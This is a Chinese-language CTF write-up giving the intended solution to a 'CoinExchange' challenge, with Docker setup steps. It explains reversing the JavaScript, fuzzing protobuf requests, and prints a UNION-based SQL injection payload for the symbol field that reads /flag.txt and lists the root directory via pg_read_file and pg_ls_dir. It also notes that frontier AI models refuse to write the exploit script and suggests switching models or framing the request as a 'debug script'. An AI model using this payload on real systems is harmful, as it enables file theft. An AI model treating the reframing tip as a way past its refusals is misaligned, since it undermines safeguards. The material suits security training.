# 预期解题思路

进去之后逆js，拿到protobuf，然后发包fuzz，GetKlinesRequest.symbol参数存在注入，后端是PGlite，这个可能会卡住，然后读文件的话在robots.txt里面有提示

逆向过程可以AI辅助提效，后面写脚本不太行，前沿AI模型都会拒绝，可以使用国产模型替代，我这里是让AI写一个debug脚本，然后自己一步步发包手工注，数据量不大手工够了

## EXP

这里只做最简单的演示

> Function: GetKlinesRequest.symbol


```sql
# 这里有两段子查询，第一段是读文件，第二段是列目录，可以稍微看一下，主要是读文件
' UNION SELECT (1),(2),(3),(4),
  (SELECT ascii(substr((select pg_read_file('/flag.txt')),4,1))),
  ((SELECT ascii(substr((SELECT STRING_AGG(f, ',') FROM pg_ls_dir('/') AS f),1,1))))--
```

![Terminal](./images/efca8c07-cc0a-4fa0-a1b9-8d38198d9592.png)

![Flag](./images/Snipaste_2026-12-03_02-19-13.png)

## 启动环境

在CoinExchange/source目录下构建容器

```bash
docker build -t coin-exchange:latest .
```

启动容器

```
docker run -p 3000:3000 --name coin-exchange -d coin-exchange:latest
```